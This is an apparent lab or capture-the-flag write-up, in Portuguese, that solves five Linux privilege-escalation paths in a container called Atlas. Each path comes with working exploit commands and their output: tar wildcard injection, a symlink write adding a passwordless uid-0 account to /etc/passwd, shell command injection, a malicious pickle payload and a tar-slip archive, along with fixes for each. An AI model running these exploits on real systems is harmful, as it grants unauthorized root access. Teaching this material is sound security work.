# Módulo 9-10 — Pós-Exploração: Elevação de Privilégios no Linux (Atlas)

Solução completa de um desafio de pós-exploração em ambiente Linux. O contêiner entrega a sessão do usuário comum **`analista`**, sem credenciais de root e sem nenhuma indicação de quais falhas existem, e esconde **cinco** caminhos de escalação independentes até root.

Convenções deste writeup:

- Tudo é feito **de dentro da sessão de `analista`**, com ferramentas nativas do sistema (`bash`, `python3`, `tar`, `find`, `getcap`, `ps`, `ln`, `su`). Nenhum passo depende de ferramenta externa ou acesso de rede.
- Cada caminho foi testado **em um contêiner limpo**, pra confirmar que funciona de forma isolada, sem depender de estado deixado por outro vetor.
- Três vetores (C1, C2, C4) terminam plantando um binário `bash` com SUID em `/tmp`, que depois é usado pra abrir um shell root. Os outros dois (C3, C5) chegam em root de formas um pouco diferentes: C3 via injeção de comando direto num binário com capability, C5 via escrita arbitrária disfarçada de restauração de backup.

## Reconhecimento inicial

Primeiro, entender o terreno: quem é `analista`, o que ele pode rodar como root, quais binários têm SUID ou capabilities, e o que está gravável:

```bash
id; whoami; uname -a
sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/passwd | grep -v nologin | grep -v false
ps aux | grep root
find /srv /opt /var -writable -type f 2>/dev/null
```

```text
analista@priv-esc-lab:~$ sudo -l
Matching Defaults entries for analista on priv-esc-lab:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User analista may run the following commands on priv-esc-lab:
    (root) NOPASSWD: /usr/local/sbin/atlas-backup
analista@priv-esc-lab:~$ find / -perm -4000 -type f 2>/dev/null
/usr/bin/passwd
/usr/bin/chfn
/usr/bin/umount
/usr/bin/su
/usr/bin/mount
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/sudo
/usr/local/bin/atlas-report
analista@priv-esc-lab:~$ getcap -r / 2>/dev/null
/usr/local/bin/atlas-inspect cap_setuid=ep
analista@priv-esc-lab:~$
```

Já dá pra separar o que é ruído do sistema (`passwd`, `su`, `mount` etc., todos padrão de qualquer distro) do que é específico desse ambiente: um `sudo` sem senha pra um script de backup, um binário SUID fora do padrão (`atlas-report`) e um binário com `cap_setuid` (`atlas-inspect`). A esses dois se somam, mais adiante, dois processos Python rodando como root. Cinco pontas, cinco vetores.

## Caminho 1 — Wildcard Injection via sudo + tar

**Problema.** `analista` pode rodar como root, sem senha, um script que empacota `/srv/atlas/inbox` com `tar`. O comando usa `*` em vez do caminho do diretório, o que significa que o shell expande o glob para os nomes de arquivo presentes ali **antes** de passar pro tar. Como esse diretório é gravável pelo próprio `analista`, é possível criar arquivos cujo nome o `tar` interpreta como opções de linha de comando, inclusive uma que executa comando arbitrário.

### Descoberta

```bash
sudo -l
cat /usr/local/sbin/atlas-backup
```

```text
#!/bin/bash
set -euo pipefail
cd /srv/atlas/inbox
/usr/bin/tar -cf /var/backups/atlas-inbox.tar *
echo 'Backup criado em /var/backups/atlas-inbox.tar'
```

Dois pontos chamam atenção: `/srv/atlas/inbox` pertence ao `analista`, e o `tar` é chamado com `*`, que o shell expande pros nomes de todos os arquivos do diretório no momento da execução.

```bash
ls -la /srv/atlas/inbox/
```

```text
analista@priv-esc-lab:~$ ls -la /srv/atlas/inbox/
total 8
drwxr-xr-x 2 analista analista 4096 Oct 15 15:44 .
drwxr-xr-x 6 root     root     4096 Oct 15 15:44 ..
```

### Causa

A combinação de dois fatores fecha o vetor. Primeiro, o glob `*`: quando o shell expande o asterisco, os nomes dos arquivos viram argumentos diretos do `tar`. Segundo, o `tar` trata qualquer argumento que comece com `--` como opção, não como nome de arquivo.

Então basta um arquivo chamado `--checkpoint=1` pro `tar` ler isso como a flag de checkpoint, e outro chamado `--checkpoint-action=exec=COMANDO` pro `tar` executar esse comando a cada checkpoint, como root, já que o script roda via sudo. O diretório gravável fecha o ciclo: o usuário sem privilégio controla exatamente quais "arquivos" o `tar` vai receber como argumento.

### Exploração

```bash
# entrar no diretório controlado pelo analista
cd /srv/atlas/inbox

# criar o payload que será executado como root
echo '#!/bin/bash' > pwn.sh
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> pwn.sh
chmod +x pwn.sh

# criar o arquivo que ativa os checkpoints do tar
touch -- '--checkpoint=1'

# criar o arquivo que define a ação do checkpoint
# (python3 é necessário por limitação do shell ao criar
# arquivos com caracteres especiais no nome)
python3 -c "
import os
dirfd = os.open('.', os.O_RDONLY)
fd = os.open('--checkpoint-action=exec=sh pwn.sh', os.O_CREAT | os.O_WRONLY, 0o644, dir_fd=dirfd)
os.close(fd)
os.close(dirfd)
"

ls /srv/atlas/inbox/
sudo /usr/local/sbin/atlas-backup
/tmp/rootbash -p
```

### Evidência

```text
analista@priv-esc-lab:/srv/atlas/inbox$ ls /srv/atlas/inbox/
'--checkpoint-action=exec=sh pwn.sh'  '--checkpoint=1'   pwn.sh
analista@priv-esc-lab:/srv/atlas/inbox$ sudo /usr/local/sbin/atlas-backup
Backup criado em /var/backups/atlas-inbox.tar
analista@priv-esc-lab:/srv/atlas/inbox$ ls /tmp
rootbash
analista@priv-esc-lab:/srv/atlas/inbox$ /tmp/rootbash -p
rootbash-5.1# whoami
root
rootbash-5.1# id
uid=1000(analista) gid=1000(analista) euid=0(root) egid=0(root) groups=0(root),1000(analista)
rootbash-5.1#
```

**Melhoria:** trocar o glob pelo caminho absoluto do diretório elimina o vetor por completo:

```bash
/usr/bin/tar cf /var/backups/atlas-inbox.tar -C /srv/atlas/inbox .
```

Assim os nomes de arquivo nunca viram argumento posicional do `tar`, e a expansão do shell sai da equação. Remover a escrita do `analista` em `/srv/atlas/inbox` seria uma segunda camada.

**Referência:** [GTFOBins: tar](https://gtfobins.github.io/gtfobins/tar/)

## Caminho 2 — SUID + Symlink Attack via atlas-report

**Problema.** Um binário SUID grava um relatório em `/srv/atlas/reports/NOME.txt`, como root. O nome é validado (só alfanumérico, hífen e underscore), o que impede path traversal direto. Só que a chamada `open()` segue links simbólicos por padrão, e o diretório de destino é gravável pelo `analista`. Basta plantar um symlink lá dentro apontando pra qualquer arquivo do sistema.

### Descoberta

```bash
find / -perm -4000 -type f 2>/dev/null
```

O binário aceita um nome e um texto, e escreve o conteúdo em `/srv/atlas/reports/NOME.txt` como root. O código-fonte, disponível em `/opt/atlas/atlas-report.c`, mostra como o caminho é montado:

```c
snprintf(path, sizeof(path), "/srv/atlas/reports/%s.txt", name);
int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
```

```bash
ls -la /srv/atlas/reports/
```

```text
analista@priv-esc-lab:~$ ls -la /srv/atlas/reports/
total 8
drwxr-xr-x 2 analista analista 4096 Oct 15 15:44 .
drwxr-xr-x 6 root     root     4096 Oct 15 15:44 ..
```

### Causa

O binário roda com privilégio de root via SUID e usa `open()` sem a flag `O_NOFOLLOW`, então segue links simbólicos sem reclamar. Como o diretório onde o arquivo é criado pertence ao `analista`, qualquer symlink plantado ali é seguido pelo processo root, permitindo escrita arbitrária em qualquer arquivo do sistema, independente das permissões reais sobre ele.

### Exploração

```bash
# symlink dentro de reports/ apontando pra /etc/passwd
ln -s /etc/passwd /srv/atlas/reports/passwd_exploit.txt
ls -la /srv/atlas/reports/

# escrever uma entrada root sem senha via atlas-report
/usr/local/bin/atlas-report passwd_exploit 'hacker::0:0:hacker:/root:/bin/bash'

cat /etc/passwd | tail -3
su hacker
whoami
id
```

### Evidência

```text
analista@priv-esc-lab:~$ ln -s /etc/passwd /srv/atlas/reports/passwd_exploit.txt
analista@priv-esc-lab:~$ ls -la /srv/atlas/reports/
total 12
drwxr-xr-x 1 analista analista 4096 Oct 31 00:22 .
drwxr-xr-x 1 root     root     4096 Oct 15 15:44 ..
lrwxrwxrwx 1 analista analista   11 Oct 31 00:22 passwd_exploit.txt -> /etc/passwd
analista@priv-esc-lab:~$ /usr/local/bin/atlas-report passwd_exploit 'hacker::0:0:hacker:/root:/bin/bash'
Relatorio salvo.
analista@priv-esc-lab:~$ cat /etc/passwd | tail -3
hacker::0:0:hacker:/root:/bin/bash
analista@priv-esc-lab:~$ su hacker
hacker@priv-esc-lab:/home/analista# whoami
hacker
hacker@priv-esc-lab:/home/analista# id
uid=0(hacker) gid=0(root) groups=0(root)
hacker@priv-esc-lab:/home/analista#
```

**Melhoria:** passar `O_NOFOLLOW` na chamada `open()` faz o processo falhar se o caminho for um symlink:

```c
int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_NOFOLLOW, 0644);
```

Além disso, transferir a propriedade de `/srv/atlas/reports/` pra root, ajustando a permissão pra que o binário ainda consiga escrever lá sem que o usuário comum crie arquivos ou links.

**Referência:** [CWE-61: UNIX Symbolic Link Following](https://cwe.mitre.org/data/definitions/61.html)

## Caminho 3 — Linux Capabilities + Command Injection via atlas-inspect

**Problema.** Um binário tem a capability `cap_setuid+ep`, o que permite chamar `setuid(0)` sem precisar de SUID. Depois de elevar o próprio privilégio, ele monta um comando `stat` com o argumento do usuário e passa pro `system()`, sem nenhuma sanitização. Como `system()` invoca um shell, qualquer metacaractere no argumento é interpretado, já com o processo como root.

### Descoberta

```bash
getcap -r / 2>/dev/null
strings /usr/local/bin/atlas-inspect
```

```text
analista@priv-esc-lab:~$ getcap -r / 2>/dev/null
/usr/local/bin/atlas-inspect cap_setuid=ep
analista@priv-esc-lab:~$ strings /usr/local/bin/atlas-inspect
...
uso: atlas-inspect CAMINHO
setuid
/usr/bin/stat %s
...
```

O binário chama `setuid` e depois roda `/usr/bin/stat` com o argumento fornecido, via `system()`.

### Causa

A capability `cap_setuid+ep` deixa o processo assumir uid 0 sem SUID. O problema é que, depois de elevar o privilégio, o argumento do usuário vai direto pro `system()` sem sanitização. Como `system()` invoca `/bin/sh -c`, metacaracteres como `;` encerram o comando original e abrem espaço pra qualquer outro comando, já no contexto de root.

### Exploração

```bash
/usr/local/bin/atlas-inspect ';bash -p'
whoami
id
```

O `;` encerra o `stat`, que falha por falta de operando, mas isso não impede o que vem depois: o `bash -p` roda com o privilégio já elevado pelo `setuid(0)`.

### Evidência

```text
analista@priv-esc-lab:~$ /usr/local/bin/atlas-inspect ';bash -p'
/usr/bin/stat: missing operand
Try '/usr/bin/stat --help' for more information.
root@priv-esc-lab:~# whoami
root
root@priv-esc-lab:~# id
uid=0(root) gid=1000(analista) groups=1000(analista)
root@priv-esc-lab:~#
```

**Melhoria:** o vetor tem duas causas independentes, e corrigir qualquer uma delas já resolve. A principal é trocar `system()` por `execv()`/`execve()`, que não invocam shell:

```c
char *args[] = {"/usr/bin/stat", user_input, NULL};
execv("/usr/bin/stat", args);
```

Além disso, `cap_setuid` só deveria existir se o binário realmente precisa trocar de usuário. Se não precisa, basta remover:

```bash
setcap -r /usr/local/bin/atlas-inspect
```

**Referência:** [GTFOBins: Capabilities](https://gtfobins.github.io/gtfobins/#+capabilities) | [CWE-78: OS Command Injection](https://cwe.mitre.org/data/definitions/78.html)

## Caminho 4 — Pickle Deserialization RCE via metrics-worker

**Problema.** Um processo Python rodando como root fica num loop, carregando com `pickle.load()` um arquivo de cache que fica num diretório gravável pelo `analista`. `pickle` não é um formato de serialização seguro para dados não confiáveis: qualquer classe que implemente `__reduce__` pode fazer o processo executar uma função arbitrária no momento do `load()`.

### Descoberta

```bash
ps aux | grep root
cat /opt/atlas/metrics-worker.py
```

```text
analista@priv-esc-lab:~$ ps aux | grep root
root   1  0.6  0.1   6196  3648 pts/0  Ss  01:33  0:00 runuser -u analista -- /bin/bash -l
root   6  0.7  0.5  15492 10672 pts/0  S   01:33  0:00 python3 /opt/atlas/restore-server.py
root   7  0.6  0.4  14748  9140 pts/0  S   01:33  0:00 python3 /opt/atlas/metrics-worker.py
```

```python
#!/usr/bin/env python3
import os
import pickle
import time

CACHE = '/srv/atlas/metrics/cache.pkl'

while True:
    if os.path.isfile(CACHE):
        try:
            with open(CACHE, 'rb') as stream:
                pickle.load(stream)
        except Exception:
            pass
    time.sleep(5)
```

O processo checa a cada 5 segundos se `cache.pkl` existe e, se existir, carrega o conteúdo.

```bash
ls -la /srv/atlas/
```

```text
analista@priv-esc-lab:~$ ls -la /srv/atlas/
total 24
drwxr-xr-x 6 root     root     4096 Oct 15 15:44 .
drwxr-xr-x 1 root     root     4096 Oct 15 15:44 ..
drwxr-xr-x 2 analista analista 4096 Oct 15 15:44 drop
drwxr-xr-x 2 analista analista 4096 Oct 15 15:44 inbox
drwxr-xr-x 2 analista analista 4096 Oct 15 15:44 metrics
drwxr-xr-x 2 analista analista 4096 Oct 15 15:44 reports
```

`metrics/` pertence ao `analista`, então dá pra criar ou substituir o `cache.pkl` livremente.

### Causa

`pickle` executa código Python arbitrário durante a desserialização. Qualquer classe com `__reduce__` pode retornar uma tupla de função e argumentos, e o `pickle` chama essa função no `load()`. Como o worker roda como root e lê um arquivo controlado pelo `analista`, dá pra injetar código executado com privilégio de root.

### Exploração

```bash
python3 -c "
import pickle, os

class Exploit(object):
    def __reduce__(self):
        return (os.system, ('cp /bin/bash /tmp/rootbash4 && chmod +s /tmp/rootbash4',))

with open('/srv/atlas/metrics/cache.pkl', 'wb') as f:
    pickle.dump(Exploit(), f)
"

sleep 10
ls -la /tmp/rootbash4
/tmp/rootbash4 -p
whoami
id
```

### Evidência

```text
analista@priv-esc-lab:~$ sleep 10
analista@priv-esc-lab:~$ ls -la /tmp/rootbash4
-rwsr-sr-x 1 root root 1396520 Oct 31 01:47 /tmp/rootbash4
analista@priv-esc-lab:~$ /tmp/rootbash4 -p
rootbash4-5.1# whoami; id
root
uid=1000(analista) gid=1000(analista) euid=0(root) egid=0(root) groups=0(root),1000(analista)
rootbash4-5.1#
```

**Melhoria:** a origem dupla do problema pede duas correções. `pickle` nunca deveria desserializar dado não confiável; `json` resolve o mesmo caso de uso sem permitir execução de código:

```python
import json
with open(CACHE, 'r') as f:
    data = json.load(f)
```

E o `analista` não deveria ter escrita em `/srv/atlas/metrics/`. Transferir a propriedade do diretório pra root impede a substituição do arquivo mesmo que o `pickle` continuasse em uso.

**Referência:** [Python docs: pickle — restrição de segurança](https://docs.python.org/3/library/pickle.html) | [CWE-502: Deserialization of Untrusted Data](https://cwe.mitre.org/data/definitions/502.html)

## Caminho 5 — Tar Slip via Symlink em extractall (restore-server)

**Problema.** Um segundo serviço Python, também rodando como root, escuta num socket Unix e extrai arquivos `.tar` de um diretório de entrada gravável pelo `analista`, usando `extractall()` sem nenhuma filtragem de membro. Um `.tar` malicioso pode conter um symlink pra um diretório arbitrário, seguido de um arquivo cujo caminho usa esse symlink como prefixo: assim a extração escreve, como root, fora do diretório de destino esperado.

### Descoberta

```bash
ps aux | grep root
cat /opt/atlas/restore-server.py
```

```python
DROP = '/srv/atlas/drop/'
DESTINATION = '/var/lib/atlas/restore'

# ...
archive = request['archive']
if not archive.startswith(DROP) or not archive.endswith('.tar'):
    raise ValueError('arquivo fora da area de entrada')

with tarfile.open(archive, 'r') as bundle:
    bundle.extractall(DESTINATION)
```

O servidor escuta em `/run/atlas-restore.sock`, aceita um JSON com o caminho de um `.tar` dentro de `/srv/atlas/drop/`, e extrai o conteúdo em `/var/lib/atlas/restore`.

```bash
ls -la /srv/atlas/
```

`drop/` pertence ao `analista`, então dá pra criar qualquer `.tar` e enviá-lo ao servidor.

### Causa

`extractall()` do Python 3.10 não filtra symlinks dentro do arquivo. Isso permite incluir no tar um symlink apontando pra um diretório arbitrário e, em seguida, um arquivo cujo caminho usa esse symlink como prefixo. Ao processar o tar em sequência, a extração cria o symlink e depois escreve o arquivo seguindo o link, efetivamente escrevendo como root fora do destino previsto.

### Exploração

```bash
# bash que será plantado com SUID
mkdir -p /tmp/tarslip
cp /bin/bash /tmp/tarslip/rootbash5
chmod +s /tmp/tarslip/rootbash5

# construir o tar malicioso com symlink
python3 -c "
import tarfile, os

with tarfile.open('/srv/atlas/drop/malicioso.tar', 'w') as tar:
    # symlink: link -> /tmp
    lnk = tarfile.TarInfo(name='link')
    lnk.type = tarfile.SYMTYPE
    lnk.linkname = '/tmp'
    tar.addfile(lnk)

    # arquivo extraído via symlink: link/rootbash5 -> /tmp/rootbash5
    info = tarfile.TarInfo(name='link/rootbash5')
    info.mode = 0o4755
    info.size = os.path.getsize('/tmp/tarslip/rootbash5')
    with open('/tmp/tarslip/rootbash5', 'rb') as f:
        tar.addfile(info, f)
"

# enviar o pedido ao socket
python3 -c "
import socket, json

msg = json.dumps({'action': 'restore', 'archive': '/srv/atlas/drop/malicioso.tar'}) + '\n'
sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
sock.connect('/run/atlas-restore.sock')
sock.sendall(msg.encode())
print(sock.recv(4096).decode())
sock.close()
"

ls -la /tmp/rootbash5
/tmp/rootbash5 -p
whoami
id
```

### Evidência

```text
analista@priv-esc-lab:~$ python3 -c "..."
{"status":"ok"}
analista@priv-esc-lab:~$ ls -la /tmp/rootbash5
-rwsr-xr-x 1 root root 1396520 Jan  1  1970 /tmp/rootbash5
analista@priv-esc-lab:~$ /tmp/rootbash5 -p
rootbash5-5.1# whoami
root
rootbash5-5.1# id
uid=1000(analista) gid=1000(analista) euid=0(root) groups=1000(analista)
rootbash5-5.1#
```

**Melhoria:** no Python 3.12+ o filtro de segurança resolve direto:

```python
bundle.extractall(DESTINATION, filter='data')
```

Em versões anteriores, a alternativa é inspecionar cada membro antes de extrair e rejeitar symlink ou path fora do destino:

```python
for member in bundle.getmembers():
    member_path = os.path.realpath(os.path.join(DESTINATION, member.name))
    if not member_path.startswith(os.path.realpath(DESTINATION)):
        raise ValueError('path traversal detectado')
    if member.issym() or member.islnk():
        raise ValueError('symlink nao permitido')

bundle.extractall(DESTINATION)
```

Transferir a propriedade de `/srv/atlas/drop/` pra root também impediria que o `analista` plantasse tars maliciosos no diretório de entrada.

**Referência:** [CVE-2007-4559 (Tar Slip clássico)](https://nvd.nist.gov/vuln/detail/CVE-2007-4559) | [Python docs: tarfile — extraction filters](https://docs.python.org/3/library/tarfile.html#tarfile-extraction-filter)

## Resumo

| # | Vetor | Falha | Técnica | Resultado |
|---|-------|-------|---------|-----------|
| C1 | `sudo` + `tar` em `atlas-backup` | glob `*` sobre diretório gravável | wildcard injection via arquivo `--checkpoint-action` | root → `rootbash` SUID |
| C2 | SUID `atlas-report` | `open()` sem `O_NOFOLLOW` em diretório gravável | symlink pra `/etc/passwd` | nova conta uid 0 (`hacker`) |
| C3 | capability `atlas-inspect` | `system()` sem sanitização após `setuid(0)` | injeção de comando com `;` | shell root direto |
| C4 | worker `metrics-worker.py` | `pickle.load()` em diretório gravável | classe com `__reduce__` maliciosa | root → `rootbash4` SUID |
| C5 | socket `restore-server.py` | `extractall()` sem filtro de symlink | tar com symlink + arquivo via link | root → `rootbash5` SUID |

**Lição comum:** nenhum dos cinco caminhos depende de exploração de memória, dia zero ou engenharia social. Todos vêm de componentes internos (`atlas-backup`, `atlas-report`, `atlas-inspect`, `metrics-worker`, `restore-server`) que receberam privilégio de root sem os controles correspondentes, operando sobre diretórios ou argumentos que o usuário comum controla. É o padrão mais básico de elevação local: enumerar o que está disponível, entender quem escreve onde, e transformar uma escrita de baixo privilégio num contexto de execução privilegiado.
